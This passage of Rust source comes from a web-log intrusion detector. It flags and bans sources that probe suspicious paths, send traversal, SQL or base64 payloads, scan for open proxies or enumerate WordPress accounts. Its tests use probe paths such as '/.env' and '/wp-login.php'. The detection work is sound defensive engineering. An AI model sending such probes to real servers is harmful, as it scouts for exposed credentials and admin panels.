            paths,
            segment_paths: Vec::new(),
            query_patterns: Vec::new(),
            query_patterns_folded: Vec::new(),
            exact_paths: Vec::new(),
            upload_script_dirs: Vec::new(),
            detect_traversal: false,
            ban_duration,
            query_ban_duration: ban_duration,
            ipv6_prefix: 128,
            inspect_base64: true,
            inspect_referer: true,
            soft_paths: Vec::new(),
            soft_query_patterns: Vec::new(),
            soft_window: Duration::from_secs(DEFAULT_SOFT_WINDOW_SECS),
            soft_ban_duration: Duration::from_secs(DEFAULT_SOFT_BAN_SECS),
            soft_seen: Mutex::new(HashMap::new()),
            soft_swept: Mutex::new(None),
            editors: Mutex::new(Editors::default()),
            payload_wave: None,
            agent_marks: false,
            user_enumeration: false,
        }
    }

    /// Set the segment / query / exact pattern lists (empty list = off).
    pub fn with_extended_matching(
        mut self,
        segment_paths: Vec<String>,
        query_patterns: Vec<String>,
        exact_paths: Vec<String>,
    ) -> Self {
        let clean = |v: Vec<String>| -> Vec<String> {
            let mut out: Vec<String> = Vec::with_capacity(v.len());
            for p in v {
                let p = p.trim().to_lowercase();
                if !p.is_empty() && !out.contains(&p) {
                    out.push(p);
                }
            }
            out
        };
        self.segment_paths = clean(segment_paths);
        self.query_patterns = clean(query_patterns);
        self.query_patterns_folded = self
            .query_patterns
            .iter()
            .map(|p| sql_canonical(p).trim().to_string())
            .collect();
        self.exact_paths = clean(exact_paths)
            .into_iter()
            .map(|p| {
                let t = p.trim_end_matches('/');
                if t.is_empty() { "/".to_string() } else { t.to_string() }
            })
            .collect();
        self
    }

    /// Flag requests whose path climbs above the root with `..` (after one
    /// or two percent-decodes). Off for [`Self::with_config`], on for
    /// [`Self::new`] and the plugin default.
    pub fn with_traversal_detection(mut self, on: bool) -> Self {
        self.detect_traversal = on;
        self
    }

    /// Directories (matched anywhere in the normalised path,
    /// case-insensitive) in which a request for a server-side script is a
    /// probe; empty = off. See [`default_upload_script_dirs`].
    pub fn with_upload_script_dirs(mut self, dirs: Vec<String>) -> Self {
        let mut out: Vec<String> = Vec::with_capacity(dirs.len());
        for d in dirs {
            let d = d.trim().to_lowercase();
            if !d.is_empty() && !out.contains(&d) {
                out.push(d);
            }
        }
        self.upload_script_dirs = out;
        self
    }

    /// Script inside an upload directory (lower-cased normalised path).
    fn upload_script_match(&self, path_lc: &str) -> Option<&str> {
        // `x.php/extra` (PATH_INFO) executes x.php as well.
        let is_script = path_lc.split('/').any(|seg| {
            UPLOAD_SCRIPT_EXTENSIONS.iter().any(|ext| seg.ends_with(ext) && seg.len() > ext.len())
        });
        if !is_script {
            return None;
        }
        self.upload_script_dirs.iter().map(String::as_str).find(|d| {
            path_lc.find(d).is_some_and(|pos| {
                let after = &path_lc[pos + d.len()..];
                after.split('/').any(|seg| {
                    UPLOAD_SCRIPT_EXTENSIONS
                        .iter()
                        .any(|ext| seg.ends_with(ext) && seg.len() > ext.len())
                })
            })
        })
    }

    /// Ban for a `query_patterns` match (see [`DEFAULT_QUERY_BAN_SECS`]).
    pub fn with_query_ban_duration(mut self, d: Duration) -> Self {
        self.query_ban_duration = d;
        self
    }

    /// Ban IPv6 sources as this prefix (0 or 128 = per address).
    pub fn with_ipv6_prefix(mut self, prefix: u8) -> Self {
        self.ipv6_prefix = prefix;
        self
    }

    /// Decode base64 tokens of the query / path and match payload patterns
    /// on the decoded text (default on). Never flags base64 by itself.
    pub fn with_base64_inspection(mut self, on: bool) -> Self {
        self.inspect_base64 = on;
        self
    }

    /// Match payload patterns in a `Referer` that is not a browser URL
    /// (default on; needs a parser filling metadata `referer`).
    pub fn with_referer_inspection(mut self, on: bool) -> Self {
        self.inspect_referer = on;
        self
    }

    /// Soft reconnaissance tier (empty lists = off), see
    /// [`default_soft_paths`].
    pub fn with_soft_tier(
        mut self,
        paths: Vec<String>,
        query_patterns: Vec<String>,
        window: Duration,
        ban: Duration,
    ) -> Self {
        let mut sp: Vec<String> = Vec::new();
        for p in paths {
            let p = p.trim().to_lowercase();
            let t = p.trim_end_matches('/');
            let t = if t.is_empty() { "/".to_string() } else { t.to_string() };
            if !p.is_empty() && !sp.contains(&t) {
                sp.push(t);
            }
        }
        let mut sq: Vec<String> = Vec::new();
        for q in query_patterns {
            let q = q.trim().to_lowercase();
            if !q.is_empty() && !sq.contains(&q) {
                sq.push(q);
            }
        }
        self.soft_paths = sp;
        self.soft_query_patterns = sq;
        self.soft_window = window;
        self.soft_ban_duration = ban;
        self
    }

    /// Built-in agent-tooling marks on (the default) or off.
    pub fn with_agent_marks(mut self, on: bool) -> Self {
        self.agent_marks = on;
        self
    }

    /// Per-value account enumeration counting on (the default) or off.
    pub fn with_user_enumeration(mut self, on: bool) -> Self {
        self.user_enumeration = on;
        self
    }

    /// Feed payload hits into an under-attack state (see
    /// [`crate::detectors::payload_wave`]).
    pub fn with_payload_wave(mut self, wave: Option<PayloadWave>) -> Self {
        self.payload_wave = wave;
        self
    }

    /// Payload patterns in a free text treated like a query string (raw,
    /// decoded once / twice, SQL-folded, traversal, base64-decoded tokens).
    /// Returns (kind, pattern).
    fn payload_match(&self, text: &str) -> Option<(&'static str, String)> {
        if text.is_empty() || (self.query_patterns.is_empty() && !self.detect_traversal) {
            return None;
        }
        let raw = text.to_lowercase();
        let once = percent_decode(&raw).to_lowercase();
        let twice = percent_decode(&once).to_lowercase();
        if self.detect_traversal {
            if let Some(t) = QUERY_TRAVERSAL
                .iter()
                .find(|t| raw.contains(**t) || once.contains(**t) || twice.contains(**t))
            {
                return Some(("query pattern", t.to_string()));
            }
        }
        let folded = sql_canonical(&decode_query(&decode_query(text)));
        if let Some(m) = self.query_pattern_match(&[&raw, &once, &twice], &[&folded]) {
            return Some(("query pattern", m));
        }
        if self.inspect_base64 {
            if let Some(m) = self.base64_payload(&percent_decode(text)) {
                return Some(("base64 payload", m));
            }
        }
        None
    }

    /// A payload inside a base64 token of `text` (case preserved).
    fn base64_payload(&self, text: &str) -> Option<String> {
        for decoded in decoded_base64_tokens(text) {
            let lc = decoded.to_lowercase();
            if self.detect_traversal {
                if let Some(t) = QUERY_TRAVERSAL.iter().find(|t| lc.contains(**t)) {
                    return Some(t.to_string());
                }
            }
            let folded = sql_canonical(&lc);
            if let Some(m) = self.query_pattern_match(&[&lc], &[&folded]) {
                return Some(m);
            }
        }
        None
    }

    /// Soft pattern id hit by `target`, if any.
    fn soft_match(&self, target: &str, ans: Answer) -> Option<(u64, String)> {
        if self.soft_paths.is_empty() && self.soft_query_patterns.is_empty() {
            return None;
        }
        let once = normalize_path_full(target, 1);
        let lc = once.path.to_lowercase();
        let t = lc.trim_end_matches('/');
        let norm = if t.is_empty() { "/" } else { t };
        // A request about WordPress accounts that was served is the block
        // editor of a logged-in user; one that failed or was slowed down
        // says nothing about who asked.
        let counts = |pat: &str| !ACCOUNT_SOFT_PATTERNS.contains(&pat) || ans.refused || ans.redirected();
        if let Some(i) = self.soft_paths.iter().position(|p| p == norm) {
            return counts(&self.soft_paths[i]).then(|| (i as u64, self.soft_paths[i].clone()));
        }
        // A screen of the WordPress dashboard that was served: only a
        // logged-in user gets it (anyone else is sent to the login page),
        // and its list filters (`edit.php?author=3`) are not reconnaissance.
        if ans.served && is_wp_admin_screen(target) {
            return None;
        }
        let (_, query) = split_target(target);
        if !query.is_empty() && !self.soft_query_patterns.is_empty() {
            let q = format!("&{}", decode_query(query).to_lowercase());
            if let Some(i) =
                self.soft_query_patterns.iter().position(|p| q.contains(p.as_str()) && counts(p))
            {
                let id = (self.soft_paths.len() + i) as u64;
                return Some((id, self.soft_query_patterns[i].clone()));
            }
        }
        None
    }

    /// Record a soft hit; `Some(distinct hits in the window)` when this id
    /// has not drawn a signal from this source within the window.
    ///
    /// Each id keeps its own time: the scoring engine adds up every signal
    /// inside its (sliding) window, so an id may draw the next one only when
    /// the earlier one has left that window. One shared window start would
    /// let two ids repeat right after it expired and count four times.
    fn soft_record(&self, key: IpNet, id: u64, now: DateTime<Utc>) -> Option<usize> {
        let window = chrono::Duration::from_std(self.soft_window).unwrap_or(chrono::Duration::zero());
        let mut seen = self.soft_seen.lock().ok()?;
        if seen.len() >= SOFT_MAX_SOURCES && !seen.contains_key(&key) {
            // A full table is swept at most once a minute: a sweep walks
            // every source, and a flood of new ones would pay that per
            // request. Until it has room the new source draws no signal
            // (counting it without remembering it would count it twice).
            let mut swept = self.soft_swept.lock().ok()?;
            if swept.is_none_or(|t| (now - t).num_seconds().abs() >= SOFT_SWEEP_GAP_SECS) {
                *swept = Some(now);
                seen.retain(|_, ids| ids.iter().any(|(_, t)| now - *t <= window));
            }
            if seen.len() >= SOFT_MAX_SOURCES {
                return None;
            }
        }
        let ids = seen.entry(key).or_default();
        ids.retain(|(_, t)| now - *t <= window);
        if ids.iter().any(|(i, _)| *i == id) || ids.len() >= SOFT_MAX_IDS {
            return None;
        }
        ids.push((id, now));
        Some(ids.len())
    }

    /// The site of an event, for [`Self::is_editor`]: its virtual host,
    /// or one site for the whole log when the source does not record it.
    fn site_key(event: &NormalizedEvent) -> u64 {
        event.metadata.get("vhost").map_or(0, |v| {
            // `Blog.Example.:443` is `blog.example`.
            let v = v.to_ascii_lowercase();
            let host = match v.rsplit_once(':') {
                Some((h, port)) if !port.is_empty() && port.bytes().all(|b| b.is_ascii_digit()) => h,
                _ => v.as_str(),
            };
            dynamic_soft_id(host.trim_end_matches('.'))
        })
    }

    /// Remember that `site` served a dashboard screen to `key`.
    fn editor_seen(&self, key: IpNet, site: u64, now: DateTime<Utc>) {
        let Ok(mut ed) = self.editors.lock() else {
            return;
        };
        if ed.seen.len() >= EDITOR_MAX && !ed.seen.contains_key(&(key, site)) {
            if ed.swept.is_some_and(|t| (now - t).num_seconds().abs() < SOFT_SWEEP_GAP_SECS) {
                return;
            }
            ed.swept = Some(now);
            ed.seen.retain(|_, t| (now - *t).num_seconds().abs() <= EDITOR_TTL_SECS);
            if ed.seen.len() >= EDITOR_MAX {
                return;
            }
        }
        ed.seen.insert((key, site), now);
    }

    /// `key` is a logged-in user of `site`: the site served it a dashboard
    /// screen within [`EDITOR_TTL_SECS`]. Its questions about accounts are
    /// the editor's (WordPress answers 404 for the author of a post whose
    /// account was deleted, 403 after the nonce expired), not a walk.
    ///
    /// The proof is the site's own answer to exactly that request (see
    /// [`is_wp_admin_screen`]), not anything the client sends. It holds
    /// where an anonymous request for `/wp-admin/post.php` is redirected or
    /// refused; a front that answers 200 to every path (a challenge page)
    /// hands it out.
    fn is_editor(&self, key: IpNet, site: u64, now: DateTime<Utc>) -> bool {
        self.editors
            .lock()
            .ok()
            .and_then(|ed| ed.seen.get(&(key, site)).copied())
            .is_some_and(|t| (now - t).num_seconds().abs() <= EDITOR_TTL_SECS)
    }

    fn compute_evidence_hash(ip: &IpAddr, path: &str) -> [u8; 32] {
        let input = format!("{ip}:path_probe:{path}");
        *blake3::hash(input.as_bytes()).as_bytes()
    }

    /// Check if the given request path matches any suspicious path.
    /// Uses starts_with to catch sub-paths like `/wp-admin/install.php`.
    fn matches_probe_path(&self, request_path: &str) -> Option<&str> {
        for probe in &self.paths {
            if request_path.starts_with(probe.as_str()) {
                return Some(probe.as_str());
            }
        }
        None
    }

    /// Segment match on a lower-cased path (see [`default_segment_paths`]).
    fn segment_match<'a>(patterns: &'a [String], path_lc: &str) -> Option<&'a str> {
        for pat in patterns {
            let mut from = 0;
            while let Some(pos) = path_lc[from..].find(pat.as_str()) {
                let start = from + pos;
                let end = start + pat.len();
                let starts_segment = pat.starts_with('/') || start == 0 || path_lc.as_bytes()[start - 1] == b'/';
                let ends_ok = pat.ends_with('/')
                    || end == path_lc.len()
                    || matches!(path_lc.as_bytes()[end], b'/' | b'.' | b'-' | b'_' | b'~');
                if starts_segment && ends_ok {
                    return Some(pat.as_str());
                }
                from = start + pat.chars().next().map_or(1, char::len_utf8);
                if from >= path_lc.len() {
                    break;
                }
            }
        }
        None
    }

    /// First query pattern found in any of the plain haystacks or (folded
    /// pattern) in any of the SQL-folded haystacks.
    fn query_pattern_match(&self, plain: &[&str], folded: &[&str]) -> Option<String> {
        for (pat, pat_folded) in self.query_patterns.iter().zip(&self.query_patterns_folded) {
            if plain.iter().any(|h| h.contains(pat.as_str()))
                || (!pat_folded.is_empty()
                    && folded.iter().any(|h| h.contains(pat_folded.as_str())))
            {
                return Some(pat.clone());
            }
        }
        None
    }

    /// Which pattern (and of which kind) matched the request target.
    fn match_target(&self, target: &str, ans: Answer) -> Option<(&'static str, String)> {
        // nginx logs a raw `"` or `\` as `\x22` / `\x5C`.
        let target = &*log_hex_to_percent(target);
        let once = normalize_path_full(target, 1);
        if let Some(p) = self
            .matches_probe_path(target)
            .or_else(|| self.matches_probe_path(&once.path))
        {
            return Some(("path", p.to_string()));
        }
        if !self.agent_marks
            && self.segment_paths.is_empty()
            && self.query_patterns.is_empty()
            && self.exact_paths.is_empty()
            && self.upload_script_dirs.is_empty()
            && !self.detect_traversal
        {
            return None;
        }
        let (raw_path, query) = split_target(target);
        let raw_path_lc = raw_path.to_lowercase();
        let once_lc = once.path.to_lowercase();
        // Second decode only when the first one left escapes behind.
        let twice = once
            .path
            .contains('%')
            .then(|| normalize_path_full(target, 2));
        let twice_lc = twice.as_ref().map(|t| t.path.to_lowercase());

        if !self.exact_paths.is_empty() {
            let trimmed = once_lc.trim_end_matches('/');
            let norm = if trimmed.is_empty() { "/" } else { trimmed };
            if let Some(e) = self.exact_paths.iter().find(|e| e.as_str() == norm) {
                // An application may serve an endpoint of that name; a probe
                // is refused. (Not a hit: the rules below still look.)
                if ans.refused || !REFUSED_ONLY_EXACT.contains(&e.as_str()) {
                    return Some(("exact path", e.clone()));
                }
            }
        }
        if self.agent_marks {
            if let Some(stem) = control_stem(&once_lc, ans.refused) {
                return Some(("control request", stem.to_string()));
            }
            let q_dec = if query.is_empty() { String::new() } else { decode_query(query).to_lowercase() };
            // Both are looked at: a weak name in the path must not hide a
            // marker in the query.
            for mark in [agent_target_marker(&once_lc, true), agent_target_marker(&q_dec, false)] {
                if let Some(TargetMark::Strong(m)) = mark {
                    return Some(("agent marker", m.to_string()));
                }
            }
            if staging_directory(&once_lc) {
                return Some(("agent marker", "zz<n> staging directory".to_string()));
            }
            if ans.refused {
                if let Some(w) = wordlist_word(&once_lc) {
                    return Some((WORDLIST_KIND, w.to_string()));
                }
            }
        }
        if !self.segment_paths.is_empty() {
            for hay in [Some(&once_lc), twice_lc.as_ref(), Some(&raw_path_lc)]
                .into_iter()
                .flatten()
            {
                if let Some(m) = Self::segment_match(&self.segment_paths, hay) {
                    return Some(("path segment", m.to_string()));
                }
            }
        }
        if !self.upload_script_dirs.is_empty() {
            for hay in [Some(&once_lc), twice_lc.as_ref()].into_iter().flatten() {
                if let Some(d) = self.upload_script_match(hay) {
                    return Some(("script in upload directory", d.to_string()));
                }
            }
        }
        if self.detect_traversal
            && (once.escapes_root || twice.as_ref().is_some_and(|t| t.escapes_root))
        {
            return Some(("path traversal", "..".to_string()));
        }
        if !self.query_patterns.is_empty() {
            // Path: raw, decoded once / twice (already resolved).
            let mut plain: Vec<&str> = vec![raw_path_lc.as_str(), once_lc.as_str()];
            if let Some(t) = twice_lc.as_deref() {
                plain.push(t);
            }
            let path_folded = sql_canonical(twice_lc.as_deref().unwrap_or(&once_lc));
            let mut folded: Vec<&str> = vec![path_folded.as_str()];
            // Query: raw, decoded once / twice (`+` kept, the historic
            // behaviour), and form-decoded twice then SQL-folded.
            let (q_raw, q_once, q_twice, q_folded);
            if !query.is_empty() {
                q_raw = query.to_lowercase();
                q_once = percent_decode(&q_raw).to_lowercase();
                q_twice = percent_decode(&q_once).to_lowercase();
                q_folded = sql_canonical(&decode_query(&decode_query(query)));
                if self.detect_traversal {
                    if let Some(t) = QUERY_TRAVERSAL.iter().find(|t| {
                        q_raw.contains(**t) || q_once.contains(**t) || q_twice.contains(**t)
                    }) {
                        return Some(("query pattern", t.to_string()));
                    }
                }
                plain.extend([q_raw.as_str(), q_once.as_str(), q_twice.as_str()]);
                folded.push(q_folded.as_str());
            }
            if let Some(m) = self.query_pattern_match(&plain, &folded) {
                return Some(("query pattern", m));
            }
            if self.inspect_base64 {
                let path_dec = percent_decode(raw_path);
                let query_dec = percent_decode(query);
                if let Some(m) = self
                    .base64_payload(&query_dec)
                    .or_else(|| self.base64_payload(&path_dec))
                {
                    return Some(("base64 payload", m));
                }
            }
        }
        None
    }
}

impl Default for PathProbeDetector {
    fn default() -> Self {
        Self::new()
    }
}

impl Detector for PathProbeDetector {
    fn name(&self) -> &str {
        "path_probe"
    }

    fn process(&self, event: &NormalizedEvent) -> Option<DetectionSignal> {
        // Inspect all HTTP events — a probe to a suspicious path is malicious
        // regardless of whether the server returned 200, 404, or 503.
        match event.event_type {
            EventType::HttpRequest | EventType::Http4xx | EventType::Http5xx => {}
            _ => return None,
        }
        if let Some(w) = &self.payload_wave {
            w.tick(event.timestamp);
        }

        let logged_target = event.metadata.get("path")?;
        let ip = event.source_ip;
        let subject: IpNet = source_key(ip, self.ipv6_prefix);
        let status: u16 = event
            .metadata
            .get("status_code")
            .and_then(|s| s.parse().ok())
            .unwrap_or(0);

        // An absolute-form target is matched as its origin form; who it was
        // addressed to decides whether it is a proxy probe.
        let absolute = split_absolute_target(logged_target);
        let (proxied, origin_target) = match &absolute {
            Some((scheme, authority, rest)) => {
                (Some((scheme.to_ascii_lowercase(), authority_host(authority))), rest.as_ref())
            }
            None => (
                event.metadata.get("target_host").map(|h| {
                    let scheme = event.metadata.get("target_scheme").map_or("http", String::as_str);
                    (scheme.to_ascii_lowercase(), authority_host(h))
                }),
                logged_target.as_str(),
            ),
        };
        let request_path = origin_target;
        let mut proxy_soft: Option<String> = None;
        if self.agent_marks {
            let method = event.metadata.get("method").map_or("", String::as_str);
            let hard = if method.eq_ignore_ascii_case("CONNECT") {
                Some("CONNECT".to_string())
            } else {
                match &proxied {
                    Some((scheme, _)) if scheme != "http" && scheme != "https" => {
                        Some(format!("{scheme}://"))
                    }
                    Some((_, host)) if is_proxy_judge_host(host) => Some(host.clone()),
                    Some((_, host)) if PROXY_DEAD_STATUSES.contains(&status) => {
                        proxy_soft = Some(host.clone());
                        None
                    }
                    _ => None,
                }
            };
            if let Some(what) = hard {
                // A scheme or host name is the sender's text; the reason is
                // kept with the ban and sent to peers.
                let what = label_text(&what);
                return Some(DetectionSignal {
                    source_ip: subject,
                    severity: 200,
                    confidence: 0.95,
                    reason: format!("Path probe: open-proxy probe '{what}' from {ip}"),
                    evidence_hash: Self::compute_evidence_hash(&ip, &format!("proxy:{what}")),
                    suggested_action: Action::Ban(self.ban_duration),
                    detector_name: self.name().to_string(),
                    timestamp: event.timestamp,
                });
            }
        }

        let ans = Answer::of(status, &event.event_type);
        let site = Self::site_key(event);
        if status == 200 && is_wp_admin_screen(request_path) {
            self.editor_seen(subject, site, event.timestamp);
        }
        let hit = self
            .match_target(request_path, ans)
            .or_else(|| {
                if !self.inspect_referer {
                    return None;
                }
                let r = event.metadata.get("referer")?;
                let lc = r.trim_start().to_ascii_lowercase();
                if BROWSER_REFERER_SCHEMES.iter().any(|s| lc.starts_with(s)) {
                    return None;
                }
                self.payload_match(&log_hex_to_percent(r))
                    .map(|(_, m)| ("referer payload", m))
            });

        let Some((kind, matched)) = hit else {
            // Soft reconnaissance tier: enumerated accounts count per value,
            // the listed patterns once each. An absolute-form target is
            // judged as its origin form first, or writing the site's own
            // name in front of every path would fold a whole sweep into one
            // hit; only a request with nothing else to it counts as a proxy
            // request, under one id for every host (the site's own names,
            // `www.` and bare, must not add up).
            let is_editor = || self.is_editor(subject, site, event.timestamp);
            let account = (self.user_enumeration && !self.soft_window.is_zero())
                .then(|| user_enumeration(request_path, ans))
                .flatten();
            if account.is_some() && is_editor() {
                return None;
            }
            // What a tool asks and a site refuses, without being proof: a
            // generic "does a missing page answer 404" request, a name the
            // frameworks use that ordinary content can carry too. The name
            // comes after the listed patterns: one of them anywhere in the
            // query must not fold a sweep of listed paths into one hit.
            let agentish = self.agent_marks && ans.refused && !self.soft_window.is_zero();
            let (p, q) = split_target(request_path);
            let p_lc = agentish.then(|| percent_decode(p).to_lowercase());
            let control = || {
                p_lc.as_deref().filter(|p| control_like_path(p)).map(|_| {
                    (dynamic_soft_id("control-like request"), "control-like request".to_string())
                })
            };
            let weak = || {
                let p = p_lc.as_deref()?;
                let weak = agent_target_marker(p, true).or_else(|| {
                    (!q.is_empty()).then(|| agent_target_marker(&decode_query(q).to_lowercase(), false))?
                });
                matches!(weak, Some(TargetMark::Weak(_)))
                    .then(|| (dynamic_soft_id("agent-like name"), "agent-like name".to_string()))
            };
            let listed = || {
                self.soft_match(request_path, ans)
                    .filter(|(_, pat)| !(ACCOUNT_SOFT_PATTERNS.contains(&pat.as_str()) && is_editor()))
            };
            let (id, pat) = account
                .map(|label| (dynamic_soft_id(&label), label))
                .or_else(control)
                .or_else(listed)
                .or_else(weak)
                .or_else(|| {
                    proxy_soft.map(|h| {
                        (dynamic_soft_id("proxy request"), format!("proxy request for {}", label_text(&h)))
                    })
                })?;
            let n = self.soft_record(subject, id, event.timestamp)?;
            let reason = format!(
                "Path probe: reconnaissance '{pat}' from {ip} ({n} distinct in {} min)",
                self.soft_window.as_secs() / 60
            );
            return Some(DetectionSignal {
                source_ip: subject,
                severity: SOFT_SEVERITY,
                confidence: SOFT_CONFIDENCE,
                evidence_hash: Self::compute_evidence_hash(&ip, &format!("soft:{pat}")),
                reason,
                suggested_action: Action::Ban(self.soft_ban_duration),
                detector_name: self.name().to_string(),
                timestamp: event.timestamp,
            });
        };

        let is_payload = matches!(
            kind,
            "query pattern" | "base64 payload" | "referer payload" | "path traversal"
        );
        if is_payload {
            if let Some(w) = &self.payload_wave {
                w.record(ip, event.timestamp);
            }
        }
        let reason = if kind == "path" {
            format!("Path probe: request to suspicious path '{}' from {}", matched, ip)
        } else {
            format!("Path probe: {kind} '{}' matched in request from {}", matched, ip)
        };
        let evidence_hash = Self::compute_evidence_hash(&ip, &matched);
        let ban = if matches!(kind, "query pattern" | "base64 payload" | "referer payload") {
            self.query_ban_duration
        } else {
            self.ban_duration
        };

        Some(DetectionSignal {
            source_ip: subject,
            severity: 200,
            confidence: 0.95,
            reason,
            evidence_hash,
            suggested_action: Action::Ban(ban),
            detector_name: self.name().to_string(),
            timestamp: event.timestamp,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;
    use std::collections::HashMap;

    fn make_http_event(
        ip: &str,
        path: &str,
        event_type: EventType,
    ) -> NormalizedEvent {
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), path.to_string());
        metadata.insert("method".to_string(), "GET".to_string());
        metadata.insert("user_agent".to_string(), "Mozilla/5.0".to_string());
        metadata.insert("status_code".to_string(), "404".to_string());
        NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: ip.parse().unwrap(),
            event_type,
            source_name: "nginx".to_string(),
            raw_line: format!("GET {path} HTTP/1.1"),
            metadata,
        }
    }

    #[test]
    fn wp_login_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        let signal = det.process(&event).expect("should detect wp-login");
        assert_eq!(signal.severity, 200);
        assert_eq!(signal.confidence, 0.95);
        assert_eq!(
            signal.suggested_action,
            Action::Ban(Duration::from_secs(259200))
        );
        assert!(signal.reason.contains("/wp-login.php"));
    }

    #[test]
    fn env_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/.env", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn xmlrpc_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/xmlrpc.php", EventType::HttpRequest);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn phpmyadmin_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/phpmyadmin", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn wp_admin_subpath_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/wp-admin/install.php", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn index_html_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/index.html", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn normal_path_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/api/v1/users", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn auth_failure_event_ignored() {
        let mut det = PathProbeDetector::new();
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), "/wp-login.php".to_string());
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::AuthFailure,
            source_name: "ssh".to_string(),
            raw_line: "test".to_string(),
            metadata,
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn http5xx_also_detected() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http5xx);
        let signal = det.process(&event);
        assert!(signal.is_some(), "Http5xx probe should be detected");
    }

    #[test]
    fn missing_path_metadata_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::Http4xx,
            source_name: "nginx".to_string(),
            raw_line: "test".to_string(),
            metadata: HashMap::new(),
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn custom_paths_config() {
        let mut det = PathProbeDetector::with_config(
            vec!["/secret".into(), "/admin".into()],
            Duration::from_secs(3600),
        );
        let event = make_http_event("1.2.3.4", "/secret", EventType::Http4xx);
        let signal = det.process(&event).expect("custom path should trigger");
        assert_eq!(
            signal.suggested_action,
            Action::Ban(Duration::from_secs(3600))
        );
    }

    // --- Phase 10: comprehensive coverage ---

    #[test]
    fn path_is_case_sensitive() {
        let mut det = PathProbeDetector::new();
        // /wp-login.php should match, /WP-LOGIN.PHP should NOT
        let event_lower = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        assert!(det.process(&event_lower).is_some());

        let event_upper = make_http_event("1.2.3.4", "/WP-LOGIN.PHP", EventType::Http4xx);
        assert!(det.process(&event_upper).is_none());
    }

    #[test]
    fn path_with_query_string() {
        let mut det = PathProbeDetector::new();
        // /wp-login.php?action=login starts with /wp-login.php
        let event = make_http_event("1.2.3.4", "/wp-login.php?action=login", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn path_with_fragment() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/.env.bak", EventType::Http4xx);
        assert!(det.process(&event).is_some()); // starts with /.env
    }

    #[test]
    fn phpmyadmin_subpath() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/phpmyadmin/index.php", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn similar_but_not_matching_path() {
        let mut det = PathProbeDetector::new();
        // /wp-content is NOT /wp-login.php or /wp-admin
        let event = make_http_event("1.2.3.4", "/wp-content/themes/style.css", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn ipv6_path_probe() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("2001:db8::1", "/wp-login.php", EventType::Http4xx);
        let signal = det.process(&event).expect("should detect");
        assert!(signal.source_ip.addr().to_string().contains("2001:db8"));
    }

    #[test]
    fn multiple_probes_same_ip() {
        let mut det = PathProbeDetector::new();
        // Each probe generates a signal independently (threshold=1)
        let event1 = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        assert!(det.process(&event1).is_some());

        let event2 = make_http_event("1.2.3.4", "/.env", EventType::Http4xx);
        assert!(det.process(&event2).is_some());

        let event3 = make_http_event("1.2.3.4", "/xmlrpc.php", EventType::HttpRequest);
        assert!(det.process(&event3).is_some());
    }

    #[test]
    fn evidence_hash_differs_for_different_paths() {
        let mut det = PathProbeDetector::new();
        let event1 = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        let signal1 = det.process(&event1).unwrap();

        let event2 = make_http_event("1.2.3.4", "/.env", EventType::Http4xx);
        let signal2 = det.process(&event2).unwrap();

        assert_ne!(signal1.evidence_hash, signal2.evidence_hash);
    }

    #[test]
    fn evidence_hash_differs_for_different_ips() {
        let mut det = PathProbeDetector::new();
        let event1 = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        let signal1 = det.process(&event1).unwrap();

        let event2 = make_http_event("5.6.7.8", "/wp-login.php", EventType::Http4xx);
        let signal2 = det.process(&event2).unwrap();

        assert_ne!(signal1.evidence_hash, signal2.evidence_hash);
    }

    #[test]
    fn default_constructor() {
        let det = PathProbeDetector::default();
        assert_eq!(det.name(), "path_probe");
        assert_eq!(det.paths.len(), 5);
        assert_eq!(det.ban_duration, Duration::from_secs(259200));
    }

    #[test]
    fn empty_path_in_metadata() {
        let mut det = PathProbeDetector::new();
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), "".to_string());
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::Http4xx,
            source_name: "nginx".to_string(),
            raw_line: "test".to_string(),
            metadata,
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn connection_event_ignored() {
        let mut det = PathProbeDetector::new();
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::ConnectionEvent,
            source_name: "test".to_string(),
            raw_line: "test".to_string(),
